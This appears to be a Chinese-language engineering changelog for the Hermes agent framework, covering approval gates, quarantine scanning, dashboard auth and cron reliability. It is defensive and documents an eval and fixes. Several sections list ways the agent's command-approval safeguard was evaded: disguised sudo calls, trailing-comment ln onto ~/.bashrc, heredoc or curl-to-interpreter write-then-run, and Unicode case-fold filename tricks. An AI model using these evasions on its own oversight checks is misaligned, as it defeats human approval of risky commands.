goal 的回合 budget 随后也理顺了一轮（commit id: 096b8e7437b、63addeb0bcd、31ae1c9d808、9eb500eeedd）。budget 耗尽的目标暂停为"turn budget exhausted (50/50)"，续跑此前只有菜单里一条含糊的 Resume goal；现在桌面卡片头部直接给"+50"按钮，`/goal continue [N]` 与 resume、unpause 共用同一个派发，CLI、TUI、桌面与消息平台行为一致。默认 budget 从 20 提到 250——20 轮让多数真实目标（一次重构、一轮测试清扫）远没到完成就暂停，用户只能守着 /goal resume 或手改配置；常量此前散在七处（两个 DEFAULT_MAX_TURNS 与网关、TUI、CLI 配置读取里的五个硬编码 20），现在全部读 session_rules.automation 的单一定义，看板 goal 模式的 worker 未显式传参时继承同一个默认，显式配置的 goals.max_turns 仍然优先、已启动的目标保留启动时的 budget。并发边界补了一道围栏：回合后裁判的比较再交换此前只按（创建时间，目标）做键，续跑保留这两项，读着上一轮状态的裁判可能把运行中的 /goal continue N 覆盖回旧 budget——GoalState 增加 round 计数、每开新一轮就推进，保存身份带上它。带符号的 N（比如 -1）不再漏成裸 resume，统一走 1-1000 的范围检查；经典 CLI 的网关代理同步转发 max_turns，否则经典 CLI 里的所有续跑命令直接抛 TypeError。

**离线评估：验证拦截真的拦得住。** 拦命令这类安全功能，天敌是伪装。`evals/approval_deny_dispatch.py` 专门回答"拦得住吗"，三个做法都可复用：

- **假靶子。** 脚本声明绝不调用特权命令：它造一个假 `sudo`，内容就是打印一行 "OWNED_EXECUTABLE_REACHED"，然后清空环境变量、把 PATH 指向这个目录。任何绕过手法若真骗过了拦截，执行到的也是这个假 sudo，测试立刻看见"被击穿"，全程零风险。
- **绕过清单。** 几十条伪装命令挨个试：`env -i sudo ...`（包一层）、`bash -c "sudo ..."`（转一道）、把命令藏进 printf 的字符串、利用 env -S 的字符串解析拼接、伪造程序名（`env --argv0`）、转义字符糊弄匹配（`printf\_SAFE`）、注释符障眼法（`echo ok # ; bash -c "sudo ..."`）。安全测试的立场是假设对手很狡猾，而不是只测正经调用会被拦。
- **断言加前后对比。** `--verify` 模式用断言机器检查：该拦的必须返回拦截状态，设计上放行的良性命令必须正常执行并输出预期内容。同一个脚本分别跑在改动前、改动后两个代码版本上，输出两份 JSON 对比，作为"这次改动没把护栏改坏"的凭证。

**下载内容的隔离区。** 从技能商店下载的包不直接信任，先写入隔离区（quarantine，专门放"待验明正身"文件的目录），跑安全扫描（`tools/skills_guard.py` 的 `scan_skill`）：结论为 dangerous 且来源非官方时硬性拒绝，连 `--force` 都不放行；结论干净再移入技能目录，全程写审计日志。拒绝信息里写清楚下一步能干什么（"先 `hermes skills inspect` 只读查看，或让作者修"），不让用户面对一句干巴巴的报错。

隔离区里藏着一个跨平台大坑：写文件必须显式 `newline=""`。Windows 的文本模式默认把换行符从 LF（`\n`）翻译成 CRLF（`\r\n`），人眼看不出区别，但内容哈希（content hash，给文件内容算的"指纹"，改一个字节指纹就完全不同）会变，"下载的包和装好的技能内容一致"这条不变量就被暗地里破坏了。项目的守法方式值得学：模拟 Windows 换行行为的测试之前就有，但另加了一个标记 `windows_only` 的测试，在**真实的 Windows** 上断言隔离区处理后的哈希等于原包哈希。测试规范里写明了理由：需要"让解释器相信自己在另一个系统上"才能通过的测试，就该去那个系统上跑。

**安装与准入分离，扫描器只有一份。** 插件目录（`plugin-catalog/`，人工维护的 YAML 清单）里的插件在收录时由人审过安全扫描结论，并设 Nous 授予的 verified 信任档（commit id: 620f3b）；条目里还有开发套件 devkit（每会话 Scratchpad）、kanban-graph、protonpass 密钥源、ngrok-ai-gateway、browserless、session-mirror、MAX.ru 消息网关、agentread（在终端工具上挂 pre_tool_call 钩子、拦下打印秘密文件的命令并给出安全替代，只能拦不能批、内部出错放行）、韩语桌面语言包等一批。用户安装固定在已审核版本上的树时，谨慎级发现不再重复弹确认（不阻塞安装），但 dangerous 级任何时刻都拦截——"审核之后才加进来的恶意代码"正是这道保底防线存在的理由。技能侧同理：CLI 安装、网页控制台、AI 自建技能三条路调的都是同一个 `scan_skill` + `should_allow_install`。检查逻辑只写一份、在不同时机被调用，才不会两套逻辑悄悄分叉。

**vault 主密钥可以交给操作系统钥匙串**（commit id: 7abb9c）。vault（Hermes 的密钥保管库）的主密钥此前存在 HERMES_HOME 的文件里；现在可以选择放进 OS 级钥匙串（macOS Keychain、Windows 凭据管理器这一类系统保管设施），迁移带验证——搬完先确认能解开，再收尾。可选开关，不打开行为不变。

**面板的写请求要经得起"是哪个页面发的"这一问**（commit id: 0073fa）。dashboard 的 cookie 登录此前只看请求本身，CSRF（跨站请求伪造，别的网页借你的浏览器带凭证发请求）类的跨站写入靠 SameSite cookie 属性挡——而同一站点不同端口或子域（same-site）的页面，SameSite=Lax 仍会带着会话 cookie 发请求。现在中间件读浏览器自己给的 `Sec-Fetch-Site` 头（`hermes_cli/dashboard_auth/middleware.py:100`）：浏览器对照实际寻址的 URL 计算这个值，页面无法伪造，反向代理后面也成立；

判定为 same-site 或 cross-site 的 cookie 写入直接拒绝，报错信息提示反向代理场景要设 `webapp.public_url`。没有 Fetch Metadata 的请求（纯 HTTP 源、非浏览器客户端）不参与判定；Webapp 自己有更严的同源检查，那部分不受影响。桌面端经网关门后的会话令牌也有了专门的头（commit id: 9bf07b）：`X-Hermes-Session-Token` 只由注册的 session-token 提供方做常数时间校验（`hermes_cli/dashboard_auth/middleware.py:173-175`、`:178-190`），bearer 缺席时才轮到它，网关的 Webapp 上只在该令牌单独可用之处生效，其余请求照走 cookie 路径（`:200-209`）。面板页面自己发出的读取随后也被限制在同一源内（commit id: 8247ac、e0f07847b8f）：`fetchJSON`/`authedFetch` 拒绝跨源 URL、按同源模式发出——即便某个面板组件被注入了外源地址，凭它发出的读取也走不出去；

写侧的 Fetch Metadata 检查管别人发的请求，读侧这道门管页面自己发的。

**会话令牌只经一次性启动链接交接。** web dashboard 的会话令牌此前可能出现在页面 HTML 或多用途 URL 里；现在令牌只通过一条一次性 launch link 交接（`/webapp/launch` 换取短时效 ticket，`hermes_cli/main_dashboard.py:1138`），页面本身不带令牌，令牌必须来自 launch link 的判定在 `hermes_cli/web_server_dashboard.py:211`；开发服务器的登录票据只交给回环直接对端、拒绝 `file:` 令牌、带令牌的页面不落盘；宿主会话令牌经独占临时文件写入（commit id: cc06d52dad、607e1e8488 等）。

**写分类随后补了三个洞**（commit id: b1689e、0612c32f51、68fbe4b994）。审批豁免此前在 `_classify_resolved_write_denial` 里提前返回，`~/.ssh/config` 与新加入门控的 shell rc 文件借着 --yolo 或一次审批逃出 safe-root 沙箱——现在只跳过凭据拒绝，protected-subpath 与 safe-root 检查照跑（`agent/file_safety.py:331` 的 `HERMES_WRITE_SAFE_ROOT` 解析）；

单段 home 的折叠只在路径开头生效（`/data/root/.bashrc` 不再变成 `/data~/.bashrc`），touch/mkdir/ln 规则的目标是 home 凭据/SSH/rc 与 Hermes 环境/配置路径，/etc 不再在内。重定向或 cp/tee 覆写受保护凭据目录下的 vault 键、加密 vault、MCP OAuth token 现在先提示。store 覆写规则此前要求目标后面是输入结束或 `&&`/`||`/`;`，一个尾随的 `2>/dev/null`、管道、注释或换行就把覆写藏住了；

sqlite3 动词前瞻停在第一个换行，heredoc 里的 `where 1=1` 清库是干净的——现在进 store 的 heredoc 一律提示，`UPDATE OR <conflict> ... SET`、`UPDATE t AS a SET` 一并匹配，`VACUUM <schema> INTO` 保持干净。POSIX 单段 home 的转义斜杠与转义分隔符随后也正确折叠（commit id: 7ebf65、3dcdb0634c、513d7764db）。Git Bash 下审批判定里的 home 路径折叠随后也按 shell 的实际读法来（commit id: 91fd29 起 5处）：含转义空格、结尾转义反斜杠的路径按 shell 实际去除反斜杠的位置折叠，配置编辑同样走审批门。审批建议的放行规则只按运行时真的会批准的命令计功（commit id: ef1ec9、f24a8a6f36）：无法匹配源命令的建议直接跳过——建议一条批不了的规则，只会让用户白批一次。

shell rc 与 SSH 配置的审批门此后把"谁来检查"分清（commit id: 344da944eca）：这扇门在提示之前就拒绝任何被拒路径（`~/.bashrc -> ~/.ssh/authorized_keys` 直接拒绝、不给可批准的假象），但那次检查此前对每次写入的每条路径都在宿主侧任务解析时跑——Docker 挂载下写者按容器内拼写判定 safe-root（`/host/project/new.txt` 写作 `/workspace/new.txt`、应当放行），早前的检查却先按宿主拼写把它拒掉。现在早期检查只在批次里确实有门要提示的路径时运行，其余写入全部按写者自己的 safe-root 检查走。

文件工具自己的读写一致性收敛进一个纯协调器（commit id: 1e8f3542ce6）：`tools/builtin/files/state.py:130` 的 `FileLedger` 集中三件事——按任务的文件视图（一个任务读过的版本记在自己名下，写入前核对该路径自读取后没有被别人改过）、跨 agent 的写入者认领（同一路径同时只有一个 agent 在写）、按 `(作用域, 路径)` 的路径锁（最后一个持有者退出即释放）。此前这些状态散在跟踪模块的混合体里，判定与 I/O 交织；拆成不碰磁盘的纯状态机后，陈旧检测的行为可以离线枚举测试。

审批历史此后还能主动挖出放行建议（commit id: 51f9fe9591、22acb4dc9f、c30af1ae25、120d782141、5843da2fff，入口合并 a7a257ee1c）。`hermes approvals suggest` 从全部历史里挖掘"人给过的审批"：只有命令命中危险命令分类器（与触发审批提示同一套分类器）且工具结果带"用户已批准"注记的运行才计数；智能审批、已有放行项、记忆授予、yolo、审批关闭放行的运行不算任何人的决定——机器自己放行的不能冒充人的意志。可提议的命令类是固定清单（`hermes_cli/approvals_suggest.py:48` 的 `_PROPOSABLE_CLASSES`，容器生命周期等六类），glob 形状逐类精确约束：绝对路径只允许锚在 root 所有的系统二进制目录（固定清单），重复调用折叠，计数横跨全部历史；只有被评审过的 glob 才会出现在提议里。固定清单是保守的选择：新的危险命令类需要显式评审后才能加入可提议范围。

**文件保护的键要按文件系统的方式比较**（commit id: 71b7be、089bc9aee5、7d7a9705bf）。AGENTS.md、SOUL.md、.cursorrules 这类保护文件的 always-ask 门此前用 Python 的 `str.lower()` 比较文件名，而 macOS 的 APFS 按完整的 Unicode 大小写折叠加归一化匹配名字——`AGENTſ.md`（长 s）在 Mac 上就是 AGENTS.md，却绕过了确认。现在保护名先归一化成 NFC 再 `casefold()` 做键（`tools/file_tools_write_guards.py:181`），操作者自定义的模式同时保留原样匹配与折叠后的匹配（commit id: 089bc9）；项目 `.env` 的读取拒绝名单同样按折叠键比较，`.env.ſtaging` 不再穿透（commit id: 7d7a97）。这类漏洞与 CERT/CC VU#604762 同源：同一串字节在不同系统上解析成不同的文件名。

**"先写后跑"的识别迎来一轮大修**（commit id: 59896c 起约 25处）。一类真实的绕过手法是命令先把脚本写到文件、同一串命令稍后再运行它（write-then-run），下载器写文件后跟一条运行（download-then-run）是它的特例。此前的识别有两条大裂缝：掩码无差别抹掉每个 heredoc 体、非 heredoc 的 `<<` 也被抹到字符串结尾——`cat <<EOF | sh`、`sh -s <<EOF` 的体、`echo $((1<<2))` 后跟的命令全部掉出底线；

下载后运行的惰性正则从每个抓取点重试，64 KB 输入要 12.8 秒。现在的做法：只有"可证无害"的 heredoc 体才从扫描副本里移除（带引号的分隔符、终止符精确、读取方在白名单、heredoc 之后无管道或列表、全文没有未知或未终止的结构）；`cat` 的体按数据丢弃，`python`/`osascript` 的体是代码，丢弃副本之外还扫描原始命令；体是移除而非抹空白，300 行 `cat <<'EOF'` 的扫描从 108 秒降到 0.16 秒。下载后运行改为两步匹配（`tools/approval_fetch_exec.py`）：先收集每个抓取段的输出目标（`-o`/`-O`/`--output`/`>`，含 curl `-O` 按 URL 基名存成文件与引号、追加写法），再核对后面的命令起点——`sudo`/`env`/`nohup`/`exec` 带变量赋值、`cd` 之后按两侧基名匹配、脚本解释器都算运行。底线档与拒绝档始终同时扫描原始命令与去体副本，绝不比主通道松；

`command -v`、`bash -n`、`node --check` 这类只查不跑的用法不算运行（`perl -c` 除外，它会执行 BEGIN 块）；`curl URL | python3 > result.txt` 这种 stdin 解释器后跟任意输出重定向也拦；分隔符带 `$'...'` 或 `$"..."` 的 heredoc 不做掩码——解析器会等一个 `$E` 行而 bash 在 `E` 就收体，中间的命令全被丢出扫描。

注释与缩进的三个读法随后按 bash 自己的规则修正（commit id: 728c87cb4b9、4922e7519eb、989ad1718d4）。其一，行尾注释会把一条 `ln` 藏出审批：ln 规则只把最后一个操作数当链接目的地、要求其后有分隔符、重定向或行尾，`ln -sf x ~/.bashrc # note` 三者皆无、不弹提示——而 shell 照样替换 `~/.bashrc`；现在起词的 `#` 也终结目的地，粘在文件名上的 `#`（`~/.bashrc#x`）仍算名字的一部分。其二，评审前剥 shell 注释的扫描器此前把反斜杠换行当普通词数据，bash 却在分词之前就删掉这一对——续行后的 `#` 开启的注释里出现引号，扫描器把它当开引号、把末行截短，评审看到的命令少了尾巴；现在词状态跨续行保持。其三，带引号分隔符的字面 heredoc 此前对 `<<` 与 `<<-` 都接受 tab 缩进的结束行，只有 `<<-` 会剥前导 tab——`<<` 下 shell 把缩进的结束行当正文复制，字面区间被提前截短、藏在里面的命令躲过硬底线。

**运行时的身份收成了一个值**（commit id: 151dc5）。此前三个独立的全局各自为政：home 覆盖、密钥范围、终端策略——85处调用点各自设置与恢复。`hermes_scope.Scope(tenant, agent, actor)`（`hermes_scope.py:99`）把它们合成一个对象、经一个 contextvar 出入（`hermes_scope.py:229`），actor 是 `Principal(id)` 或 `System(reason)`；`agent/runtime_scope.py:167` 的 `bind_profile_scope` 绑定档案范围并保证一起恢复。范围随后新增了所有权（commit id: 1bd13e）：Scope 增加 keyword-only 的 owner（Principal 或 Group）与 role（owner/manager/member），TurnScope 增加 `fence: Fence(epoch, generation)`（`hermes_scope.py:85`），`bind_turn`（`agent/runtime_scope.py:184`）要求它——回合的身份从此带着它运行时所在的 epoch 计数。

**epoch 推进的门按事实收紧**（commit id: 7aaf9f）。`begin_runtime_epoch()`（`hermes_state_runtime.py:160`）的 docstring 一直说调用方必须持有档案所有权锁，但没有检查：任何能打开 store 的进程都能推进 epoch，而 epoch 是每次写入核对的围栏——属主在启动时只取一次，一次越权的推进就让活着的网关永久站在围栏之外，之后每次写入都报 stale_epoch 直到重启，/reset 也救不回来；一个普通 agent 回合里的脚本打开 store 调用它就能到达。推进即接管：档案的 gateway.lock 指着活着的他者时拒绝推进，持锁调用方总是允许，无主 store 随便接管。判定随后改按 flock 而非记录（commit id: 77586b），持有一个已授予的保留同样获得推进权（commit id: 2dade9）；繁忙的 /moa 保持它到达时的停止 epoch（commit id: 8090a9）。

**审批回执的恢复随后补了一批洞，其中一个是安全级的**（commit id: 4bf574）。对端刷新的回执在存储里记 `source='local'` 并保留自己的平台；把它恢复成 `local` 之后，以创建标签为键的使用方全部失灵——编辑器范围只为 `acp` 安装 ACP 编辑审批器、本地交互审批只认 cli/tui/gui/acp，一条 ACP 聊天的编辑审批就此丢失，编辑不经审批就能写入。现在恢复的回执保留它的审批、目录与字段名。同批修复：以 `local` 来源或空模型写入的策略也能恢复（commit id: 5d5b1d、0579addc71）；

本构建已不认识的策略键，其已存回执被采纳而不是整个丢弃（commit id: 891100）；存储 cwd 按另一平台拼写法记录的回执可恢复（commit id: bc3f2d）；格式错误的回执在诊断里指名字段（commit id: 7341d4、36e764be59），拒绝的回执指名拒绝它的检查（commit id: 71c395），每套被丢弃的键按名字记录一次、端到端断言固定（commit id: 004385、c05aa63a0f）。**脱敏的边界随后堵上了一条绕行道**（commit id: f414c9）：codex app-server 运行时在 `CodexEventProjector` 里构建助手行、从 `_persist_projected_messages` 刷盘，绕过了 `build_assistant_message` 的掩码——模型在推理或回复里引用的凭据逐字进了 state.db 与全文索引（chat-completions 路径两条都掩码）；

现在脱敏做在存储边界。**Windows 的监听套接字在一串 AcceptEx 失败下保持打开**（commit id: 9a837a 起 7处）：`getpeername()` 的 WinError 10014 会让 CPython 关掉监听套接字，桌面端从此连接被拒而网关进程还活着；监听队列里的重置、accept 提交期间的对端重置、关停抢先于投递各有处置，Windows 的 accept 守卫在监听启动之前安装。

被门控抑制的定时会话行有了收尾（commit id: 10c420、169a33fcdf）。网关拥有的定时准入在提交时就写下 `local-*` 会话行，早退（监控无变化、`wakeAgent=false`、负载被阻止或为空、配置拒绝、存储获取失败）此前完全跳过收尾，短周期监控任务每天积累大量从未活动的行。新增的 `_end_suppressed_cron_session` 通过所有者借出的句柄、在受限代理下把行标题与工作目录写好后以 `cron_suppressed` 结束，供清理器回收（`cron/scheduler_session_cleanup.py:7`、`:35` 的 `finish_cron_run`、`cron/scheduler.py:2627` 的调用点）。清理尽力而为且有界，不改变运行结果、不持有调度守卫；活动工作线程拥有拆解时延迟结算，否则本次触发立即结算，门控、导入与作用域构造失败共享同一个清理决策，抑制时保留已结束的收据与准入供惰性恢复、绝不删除。

Kanban 的唤醒在本地聊天里也看得见了（commit id: 6488af、290aac743e）。本地路由上的 Kanban 唤醒以 `internal_notification` 卡片投递，卡片文本取唤醒正文第一行；存储行仍保持 machinery 类型，消息平台路由不带卡片——空闲的经典 CLI 因此会打开一个由网关准入的回合并把内容画出来（`gateway/wake.py:125` 的 `_local_receipt`、`:156`）。拆分批次共用回执的问题也修了：通知器把一批拆成诊断唤醒与结果唤醒时，每条的 `receipt` 从自己的文本推导，不再两个唤醒都带上最后一组的回执。

**interval loop（会话内的定时循环）的 tick 有了自己的归属账。** interval loop 让一个会话按固定间隔自动触发一轮（`/loop 10m /my-skill`，每 10 分钟把技能当一次输入执行）；它的 tick 可以排队在一条正在运行的回复后面（#161293），但作为内部回合跳过了入站的紧急停止门——`hermes pause` 期间排着的 tick 照常启动。现在认领守卫在暂停下扣住这类回合、释放认领且不消耗运行次数，`hermes resume` 之后观察器照常把它触发（commit id: 6460838be79）。slash 命令形态的 tick 的完成时序也修了（commit id: 49756b35040）：观察者在 handle_message 一返回就完成 tick、清掉事件携带的认领，而技能命令刚派生的回合随后到达认领守卫时被当作已停止 loop 的 tick 丢弃——带 `--times 1` 的 loop 因此一次都没执行；现在 slash tick 的事件携带空认领，守卫放行。陈旧路由的完成属主判定补了最后一个分支（commit id: 4eed4852118）：路由指着一个嵌套 worker 而用户已把父行恢复成聊天时，属主攀爬带着已清空的路由越过被收养的父行、一路爬到 /resume 关掉的那一行，接管证明在那里停下，结果被判丢弃而属主还活着；陈旧路由攀爬之后，仍带委托标记的聊天属主行按恢复判定处理——恢复把路由交回给它就投递，证明失败或路由挂起才丢弃。

**看板卡片在派工之前先确认模型可用。** 卡片创建时没有 `--model`、profile 也没有 `model.default` 时，旧路径把空模型交给 worker，提供方侧回 400 或干脆静默失败。现在创建与派工两端共用一份预检（`hermes_cli/kanban_worker_preflight.py:8` 的 `task_model`）：依次取卡片 `--model`、profile 的默认模型与试用模型、命名端点的模型、提供方目录默认值，全部落空才以 `invalid_params(field=model)` 拒绝，拒绝文案先给卡片自己的补救命令、再给 profile 的补救命令并写出 `HERMES_HOME`（`:149` 的 `missing_model_detail`）。预检在 worker 进程存在之前执行（`hermes_cli/kanban_db_dispatch.py:2696`），配置后端不可用单独归类为基础设施失败、释放认领且不消耗重试次数（`kanban_worker_preflight.py:108` 的 `ProfileConfigUnavailable`）。判定"这个模型的端点是不是自托管"有意保守：命名端点先读自己的地址，裸 custom 与裸 openrouter 依次看 `CUSTOM_BASE_URL`、`model.base_url`、`OPENROUTER_BASE_URL`，内置提供方同时考虑 scoped 的 `*_BASE_URL`、注册表默认值与托管的 llama.cpp 服务，`*.ts.net`、`*.home.arpa`、`*.internal`、`*.lan` 计入自托管，IP 字面量按 `is_local_endpoint` 的作用域规则判定（`:91` 的 `_self_hosted`）。保守的收益是云端模型 id 不会被送给本地服务器，代价是模型其实配好了、预检却证明不了时，卡片会被推迟到下一次调度——这一批修补里大半就是让预检跟上运行时的每一种分支。

派发的 worker 上限随后收进一处（commit id: af64d2ae2aa、0ba455f5831）。桌面端每次看板编辑（创建、修改、删除、批量）后都发一次派发请求，这条路由此前只带 max_spawn=8，而 dispatch_once 把缺失的 max_in_progress 与每 profile 上限当"无上限"——一次卡片编辑就能越过两个配置上限、把所有就绪卡片全部启动。上限解析收进 `kanban_db_dispatch.resolve_dispatch_caps` 一处，dashboard 路由、`hermes kanban dispatch` 与独立守护进程共用（守护进程此前只读 max_in_progress，也开始遵守每 profile 上限与默认指派）；显式的 ?max= 与 --max 只替换 kanban.max_spawn、绝不放宽进行中上限，dashboard 路由不再硬编码 8。`max_spawn: 0`（网关的"什么都不启动"设置）随后也不再被正整数解析折叠成无上限，手动派发同样保持暂停。

PR 验收也补了一类不可验证的证据（commit id: 2c4492）：GitHub 的 commit status 只暴露触发者、不暴露发起来源的 App ID，仓库若把必需检查固定到某个 App、而该检查以 commit status 形式存在，App 归属就无法验证；旧逻辑把它当作缺失，结论与证据都不完整。现在保留观察到的状态（名字、ID、URL、head sha、结论、要求的 App ID），分类为 `unverifiable_app`、`ok` 为 false，并写入明细与恢复方式——要求用 `kanban_block` 保留任务与工作区，不允许删掉来源固定或强制完成（`hermes_cli/kanban_pr_acceptance.py:228`）。这类卡片只能人工确认真实归属，换来的是证据不被丢弃、也不会被误判为通过。

**看板任务支持"停靠到某个时刻"，worker 认领带进程指纹。** 看板任务此前只能立即或手动唤醒；现在支持 `SCHEDULED_UNTIL` 标记（严格解析散文时间、逗号小数与遗留文本事件 id，naive 时间按配置时区读），停靠任务到期由后台定时唤醒（`hermes_cli/kanban_db_schedule.py:129` 的 `wake_due_scheduled`），`scheduled_until` 列原子回填。执行侧：worker 在提交 owner 前自注册客户端 PID（`hermes_cli/kanban_db_dispatch.py:1464` 的 `_set_worker_pid`，带重启稳定的进程指纹，捕获失败记 `UNVERIFIED_WORKER_FINGERPRINT` 而非裸 PID），启动但未拿到 PID 的 owner 准入暂停回收；悬空 run 先回收再唤醒到期停靠，防止唤醒一个已被判死的 run（`hermes_cli/kanban_db_schedule.py:54` 的标记解析、`hermes_cli/kanban_worker_client.py:149` 的 worker 侧认领；commit id: c7ec353126、8bca5c1a4d 等）。

## 定时任务（cron）

`cron/` 目录实现了"自然语言约任务，到点自动跑，结果推送到聊天平台"。一次到点执行从头到尾是这样走的：

```mermaid
flowchart TD
    TICK["调度器 tick（每轮检查到期任务）<br/>tick 锁：多进程重叠时只有一个真正检查"] --> LOCK["jobs.json 文件锁（Unix fcntl / Windows msvcrt）<br/>都没有就退化成进程内锁，不报错瘫痪"]
    LOCK --> RUN["执行任务（按 profile 隔离：<br/>用它自己的目录、密钥、技能跑）"]
    RUN --> OUT["输出存 output/{任务ID}/{时间戳}.md<br/>定义与产物分开，逐次留档可回看"]
    OUT --> DELIVER["经投递队列送回 Telegram / Discord 等平台<br/>失败有专门的事故记录和重试通道"]
```

任务清单存在 `~/.hermes/cron/jobs.json`，每次执行的输出存 `output/{任务ID}/{时间戳}.md`：定义和产物分开，逐次留档可回看。cron 表达式（`0 9 * * *` 这类"每天九点"写法）用标准库 croniter 解析，且**延迟导入**：不用 cron 表达式的会话不付这个加载成本。每次触发的提示词还带上实际运行时间（commit id: 3166c4）：系统提示词里的时间戳只到日期——逐字节不变才能命中缓存——于是一次 cron 触发不知道自己几点跑的，07:00 的晨报与 19:00 的重试分不出来，对时间敏感的报告要么编一个时间、要么花一次工具调用去跑 `date`。`_build_job_prompt` 在 cron 提示之后紧跟一行 `[CURRENT RUN TIME: <星期, 日期 时:分 时区>]`（`cron/scheduler_prompt.py:294-296`、`:357`）；`_CRON_HINT` 常量本身保持逐字节不变，这一行放在每次运行都会变的那部分里、位于技能块的稳定前缀之后，跨次运行的技能缓存不受影响——又一个"会变的东西不进系统提示词"的例子。

可靠性是三层朴素手段叠出来的。

- **跨进程文件锁。** jobs.json 被定时器、CLI、网关多个进程读写，Unix 用 fcntl、Windows 用 msvcrt 加锁，两个都没有就退化成进程内锁而不是报错瘫痪；调度器的 tick（每次检查到期任务的动作）另有自己的锁，多个进程重叠时只有一个真正执行检查。
- **原子写入。** 先写临时文件，再一次性替换目标文件；写一半断电也只会留下完整的旧文件或完整的新文件，不会留下半成品。
- **心跳文件。** 定时器线程每轮刷新 `ticker_heartbeat`，`hermes cron status` 靠它区分"网关进程活着"和"网关里干活的线程活着"，线程悄悄死掉而进程还在的情形不再误报健康。

错过的到点次怎么补有了一串明确的优先级。追赶窗口（一次错过的 cron 到点后，多晚之内仍补跑而不是跳过）此前对每个任务都取"任务周期的一半"、再钳到 120 秒到 2 小时；任务随后可以用 `grace_minutes` 覆盖，0 到 1440 分钟，0 表示绝不补跑（commit id: b81e71）——0 是有效值不是"没设"，两条写入路径共用同一个归一化辅助函数，免得 Python 把 0 当 False 吃掉。判定单个到点次补不补时，按优先级取第一个生效的答案（2026-10-31 合并）：任务显式声明了 `catch_up` 就听它的——`true` 压过 `grace_minutes`，声明过的任务照补，哪怕已经晚过窗口；没声明的 one-shot 任务（只跑一次的任务）有 120 秒的固定宽限；其余任务按 `grace_minutes`，没配再落到全局 `cron.catch_up_missed`。一层层问下去，第一个有答案的地方定案。

一次性时间戳的时区随后按任务自己钉的时区读取（commit id: 480722fe98、65503b232f）。文档一直承诺无偏移的一次性时间戳（`2026-06-01T09:00:00`）按任务的 timezone 字段解读，但 `parse_schedule` 在写记录前先贴上 profile 时区，存储值总带偏移——profile 在洛杉矶、任务钉香港时，九点被存成 09:00-07:00，晚触发 15 小时。`parse_schedule` 增加 `timezone` 参数（`cron/jobs.py:788`，接受记录或时区名，与 `compute_next_run` 同形），无偏移时间戳按 `zone_for_job`（`:830`）落时区；所有解析入口都传入：创建、更新（重复推导与设置应用两路）、一次性重排、profile 分发合并与 cronjob 工具的更新路径，未钉时区的任务保持 profile 时区；Slack 线程视界检查同样传入任务时区（`cron/job_args.py:61`），临近的一次性任务不再被判成几小时之外。解析函数多了必传的上下文参数，旧调用遗漏即回归为 profile 时区。

跑歪了的到点次也能中途叫停（2026-10-31 合并）。Stop 请求不直接终止进程，而是在档案的 `cron/cancels/` 目录写一个以执行 ID 命名的标记文件（`cron/cancellation.py:35-44`，临时文件加原子链接创建，重复请求幂等——写两次也只有一个标记）；执行中的任务在自己能检查的点上看到标记就收手，结果记为 `cancelled`。`cancelled` 是终态：执行记录（ledger，每次执行一条的持久记录）的各读取方——回执恢复、外部 worker 等待者、失去属主的清扫——都把它当"已结束"对待，不重放、不重新登记（`cron/executions.py:43`）。

生命周期守卫对 cron 脚本的扫描读取挪进了独立子进程（commit id: 9d0852bd7f8，`cron/script_reader.py:1` 的模块注释）。守卫要读脚本内容做安全扫描，一次卡在内核里的读取会占住父进程的 SQLite registry 锁；读取器现在作为独立子进程运行、只 import `os`/`stat`/`sys` 保持启动快，结果走 stdout 单通道——`T` 加脚本文本、`S` 表示无物可扫（缺失、目录、编译二进制：先嗅探前 4KiB 的可执行魔数）、`U` 加原因码（超出字节上限、设备或 FIFO 或 socket、云文件提供方的占位路径），每个结果以 NUL 字节收尾；空输出、截断输出与一切意外都按读取失败处理，守卫 fail closed。

瞬时失败的重试阶梯也学会了不越界（commit id: 3996bf7b3c、0c05be59f7、2ff0bb5e02）。瞬时失败会被标记为可静默重跑，但两类 run 重跑会出事：监控任务在 agent 运行前就存了变化源哈希，重跑看到"无变化"静默成功，该报的变化永远不报；手动 run-now 或被单发提示词 scope 的 run，完成即作废提示词并保留 pending 槽，重试会把下一个计划槽换成基础提示词的重跑。这两类现在与预运行脚本一样不被标记——失败即告警，重试阶梯不适用（`cron/unreachable_retry.py:100` 的 `flag_transient_retry_failure`、`:112-116` 的豁免清单）；受限回合里"没跑工具就成功"的判定改从回合的工具计数得出，预运行脚本任务绝不因此被重跑。

**restart-safe 外部 worker 与网关重启之间的交接各自补齐了归属。** 独立 systemd scope 里运行的 cron worker，它的 fire claim（触发认领，记录"这次到点是哪个网关触发的"）由派发网关写入自己的 `host:pid`；网关重启后旧 PID 对应的进程已退出，存活检查判定认领失效、同一任务被重新触发，而旧 worker 还在 scope 里运行——结果被丢弃且没有事故记录（#136188）。现在 worker 完成接管并原子写好 ack 文件之后，把 `adopted_by` 写进认领记录、原来的 `by` 保持不变继续做比较令牌（`cron/fire_claim_loss.py:23-69`、`cron/scheduler_ownership.py:155-158`），原网关重启不再释放活跃 worker 的认领；认领已被新网关抢走时按已 ack 的路径静默结算，只有"已完成的工作因丢认领而被丢弃"才记 cron_incidents 事故——重叠触发未干活与人工取消不产生误报。批量触发时多个 worker 同时接管执行记录，SQLite 锁冲突（`SQLITE_BUSY`/`SQLITE_LOCKED`）此前让任务直接丢失（#135487）；现在只对锁冲突做带抖动的指数退避重试，总时长从 worker 自己首次尝试起算；重试耗尽后由父等待器读取持久化的执行记录判定"从未接管成功"，只走一次派发失败汇报（`cron/scheduler_adoption.py:68-85`）。子进程退出而磁盘上已有 ack 文件时按已 ack 路径处理，两轮轮询间隙完成"写 ack 后退出"的 worker 不再被误报崩溃。网关重启时的排空统计也不再等任何 scope 隔离的 worker：重启只数非隔离的运行（`gateway/run_shutdown.py:821-831`），长任务不会把重启拖延整个 cron 排空窗口。

**cron 失败按来源分诊，通知走失败分道。** 脚本与监视器崩溃此前共用一套措辞，排查时分不清"跑过但失败了"与"没跑成"。现在崩溃按来源分类（`cron/scheduler_failure_copy.py:26` 的 `classify_cron_failure_reason`），provider 失败与来源失败分开措辞。通知走失败分道：被拒投递的目标从收件清单中剔除、镜像设置在过滤后保持、隐藏通知记账为 suppressed、每个窗口一条提醒并保留 run 身份，失败投递在运行结束后仍可见（`cron/scheduler_delivery.py:111` 的镜像开关、`:150` 的资格判定）。投递面：投递到 Bot Chat 时若拨号前死亡则停放（park/defer，`cron/bot_chat_legacy.py:25` 的 `defer`、`:80` 的 `park`，属主态瞬时拒绝时延后重试），停放辅助收敛到该单模块；手动 cronjob 走 profile 投递适配器；job 自带 bot 仍骑被路由的主平台。任务分类按"工作在哪执行"划分重启安全性（commit id: 0955e97163、f2b1552d03 等）。

